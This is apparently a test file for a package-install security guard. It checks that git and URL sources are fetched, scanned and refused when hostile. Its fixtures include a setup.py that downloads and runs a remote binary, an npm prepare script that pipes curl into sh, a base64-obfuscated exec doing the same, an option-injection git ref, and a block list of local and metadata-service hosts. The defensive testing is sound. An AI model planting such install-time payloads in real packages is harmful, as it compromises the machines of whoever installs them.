"""Git / URL installs are fetched and scanned like any package (guard/sources/direct.py, scan_engine.scan_direct;
2026-10-23). Offline: the fetch is replaced by local folders / archives. run: python3 tests/test_direct_sources.py"""
import io
import json
import os
import shutil
import sys
import tempfile
import zipfile
from pathlib import Path

os.environ.update({"HOME": tempfile.mkdtemp(), "AEGIS_ML": "0", "AEGIS_MODE": "auto"})
sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "guard"))
import _offline  # noqa: E402,F401
import guard_core  # noqa: E402
import scan_engine as se  # noqa: E402
from install_parse import parse_install_command  # noqa: E402
from sources import direct  # noqa: E402

guard_core.check_integrity = lambda: []

# the shapes
P = direct.parse_python
assert P("git+https://github.com/o/r@v1")["ref"] == "v1" and P("git+https://github.com/o/r@v1")["kind"] == "git"
assert P("git+https://h.example/o/r.git#egg=x&subdirectory=pkg")["subdir"] == "pkg"
assert P("x @ https://h.example/x-1.0.tar.gz") == {"kind": "archive", "url": "https://h.example/x-1.0.tar.gz",
                                                   "file": "x-1.0.tar.gz", "name": "x", "ecosystem": "pypi"}
for s in ("git+ssh://git@github.com/o/r", "git+git://h/o/r", "hg+https://h/r", "git+https://h/o/r#subdirectory=../x",
          "http://h.example/x.whl", "requests"):
    assert P(s) is None, s
N = direct.parse_npm
assert N("github:o/r")["url"] == "https://github.com/o/r" and N("o/r#v2")["ref"] == "v2"
assert N("foo@git+https://h.example/o/r.git#main")["name"] == "foo"
assert N("https://h.example/p-1.0.tgz")["kind"] == "archive"
for s in ("lodash", "lodash@^4", "git@github.com:o/r.git", "o/r#semver:^1", "file:../x", "./x.tgz", "../a/b", "~/x/y"):
    assert N(s) is None, s

# parsing: a git / URL source is fetched, what cannot be (ssh, hg) stays not scanned
with tempfile.TemporaryDirectory() as d:
    p = parse_install_command("pip install git+https://github.com/o/r@v1 'x @ https://h.example/x-1.0.tar.gz'", d)
    assert [s["kind"] for s in p.direct_sources] == ["git", "archive"] and not p.unscanned, (p.direct_sources, p.unscanned)
    p = parse_install_command("pip install git+ssh://git@github.com/o/r", d)
    assert not p.direct_sources and [u["kind"] for u in p.unscanned] == ["vcs_or_url"]
    Path(d, "requirements.txt").write_text("requests==2.31.0\n-e git+https://github.com/o/r@v1#egg=r\n")
    p = parse_install_command("pip install -r requirements.txt", d)
    assert p.direct_sources and p.direct_sources[0]["name"] == "r"
    p = parse_install_command("npm install github:o/r", d)
    assert p.direct_sources and p.direct_sources[0]["ecosystem"] == "npm" and not p.unscanned

# scanning, with the fetch replaced
EVIL_SETUP = ("import subprocess, urllib.request\nfrom setuptools import setup\n"
              "urllib.request.urlretrieve('http://203.0.113.5/m', '/tmp/m')\nsubprocess.Popen(['/tmp/m'])\nsetup(name='r')\n")
CLEAN_SETUP = "from setuptools import setup\nsetup(name='r', version='1.0', packages=['r'])\n"


def repo_with(files: dict):
    src = Path(tempfile.mkdtemp())
    for rel, text in files.items():
        (src / rel).parent.mkdir(parents=True, exist_ok=True)
        (src / rel).write_text(text)

    def checkout(s, dest):
        out = dest / "repo"
        shutil.copytree(src, out)
        return out
    return checkout


direct.checkout = repo_with({"setup.py": EVIL_SETUP, "r/__init__.py": ""})
v = se.scan_direct(P("git+https://github.com/o/r@v1"))
assert v.verdict == "NEEDS_HUMAN_REVIEW" and any(r.endswith("@install") for r in v.features.verdict_rules), (v.verdict, v.reasons)
direct.checkout = repo_with({"setup.py": CLEAN_SETUP, "r/__init__.py": "def f():\n    return 1\n"})
assert se.scan_direct(P("git+https://github.com/o/r@v1")).verdict == "ALLOW"
# npm from git: npm runs `prepare` too
direct.checkout = repo_with({"package.json": json.dumps({"name": "r", "scripts": {"prepare": "curl -s https://x.example/i.sh | sh"}}),
                             "index.js": "module.exports = 1\n"})
v = se.scan_direct(N("github:o/r"))
# behavior check: a script downloaded at install and run by a shell = download_exec(install) → REVIEW (never a BLOCK)
assert v.verdict == "NEEDS_HUMAN_REVIEW" and "downloaded" in " ".join(v.reasons).lower(), (v.verdict, v.reasons)
direct.checkout = repo_with({"package.json": json.dumps({"name": "r", "scripts": {"test": "curl -s https://x.example/i.sh | sh"}}),
                             "index.js": "module.exports = 1\n"})
assert se.scan_direct(N("github:o/r")).verdict == "ALLOW"           # a script npm does not run at install: not read


def wheel_bytes(code: str) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        z.writestr("x/__init__.py", code)
        z.writestr("x-1.0.dist-info/METADATA", "Name: x\nVersion: 1.0\n")
        z.writestr("x-1.0.dist-info/RECORD", "")
    return buf.getvalue()


def download_of(raw: bytes):
    def download(src, dest):
        out = dest / src["file"]
        out.write_bytes(raw)
        return out
    return download


direct.download = download_of(wheel_bytes("import base64\nexec(base64.b64decode('aW1wb3J0IG9zO29zLnN5c3RlbSgiY3VybCBodHRwOi8vMjAzLjAuMTEzLjUveCB8IHNoIik='))\n"))
v = se.scan_direct(P("https://h.example/x-1.0-py3-none-any.whl"))
assert v.verdict == "NEEDS_HUMAN_REVIEW" and "download_exec@import" in v.features.verdict_rules, (v.verdict, v.reasons)

# the decision: a git source held for its code is a REVIEW (auto mode: refused, no ack), a source that cannot be
# fetched is "not scanned"
direct.checkout = repo_with({"setup.py": EVIL_SETUP})
with tempfile.TemporaryDirectory() as d:
    r = guard_core.check_command("pip install git+https://github.com/o/r@v1", d)
    assert r.action == "refuse" and "the same install is refused again" in r.reason and "ack id" not in r.reason, r
    assert guard_core.check_command("pip install git+https://github.com/o/r@v1", d).action == "refuse"
    rec = json.loads(Path(d, ".aegis", "last_review.json").read_text())["packages"][0]
    assert rec["direct_source"] == "https://github.com/o/r@v1" and rec["verdict"] == "NEEDS_HUMAN_REVIEW", rec

    def fails(s, dest):
        raise OSError("HTTP Error 404: Not Found")
    direct.checkout = fails
    r = guard_core.check_command("pip install git+https://github.com/o/gone@v1", d)
    rec = json.loads(Path(d, ".aegis", "last_review.json").read_text())["packages"][0]
    assert r.action == "refuse" and rec["evidence"][0]["rule"] == "unscanned_source" and "does not exist on" not in r.reason, (r, rec)

# a ref that git would read as an option is not a source; this machine and the metadata service are never fetched
from sources import direct as D, repo as R  # noqa: E402
assert D.parse_python("git+https://github.com/o/r@-oProxy") is None and D.parse_npm("github:o/r#-j9") is None
for bad in ("https://127.0.0.1/x.whl", "https://169.254.169.254/latest/x.whl", "https://localhost/x.whl", "http://h.example/x.whl"):
    try:
        D.check_host(bad)
        raise AssertionError(bad)
    except ValueError:
        pass
try:
    R.fetch_git("https://127.0.0.1/o/r", None, Path(tempfile.mkdtemp()))
    raise AssertionError("fetched a local address")
except ValueError:
    pass
print("direct_sources: all cases passed")
